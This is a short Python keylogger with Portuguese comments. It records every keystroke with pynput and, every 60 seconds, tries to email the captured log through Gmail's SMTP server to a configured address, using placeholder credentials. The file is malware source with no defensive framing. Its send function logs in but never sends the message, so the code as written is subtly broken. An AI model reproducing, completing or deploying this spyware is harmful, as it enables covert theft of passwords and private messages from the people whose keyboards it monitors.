from email.mime.text import MIMEText
from threading import Lock, Timer
import smtplib
from pynput import keyboard

log = " "

#CONFIGURAÇÃO EMAIL
EMAIL_ORIGEM = "email-origem"
EMAIL_DESTINO = "email-destino"
SENHA_EMAIL = "senha"

def enviar_email():
    global log
    if log:
        msg = MIMEText(log)
        msg["Subject"] = "Dados capturados pelo keylogger"
        msg["From"] = EMAIL_ORIGEM
        msg["To"] = EMAIL_DESTINO

        try:
            server = smtplib.SMTP("smtp.gmail.com", 587)
            server.starttls()
            server.login(EMAIL_ORIGEM, SENHA_EMAIL)
        except Exception as e:
            print("Erro ao enviar", e)

        log = " "

    # Agendar o envio a cada 60 segundos
    Timer(60, enviar_email).start()

def on_press(key):
    global log
    try:
        log+= key.char
    except AttributeError:
        if key == keyboard.Key.space:
            log+=" "
        elif key == keyboard.Key.enter:
            log+="\n"
        elif key == keyboard.Key.backspace:
            log+="[<]"
        else:
            pass #ignora o resto

# Inicia o Keylloger e o envio automatico
with keyboard.Listener(on_press=on_press) as listener:
    enviar_email()
    listener.join()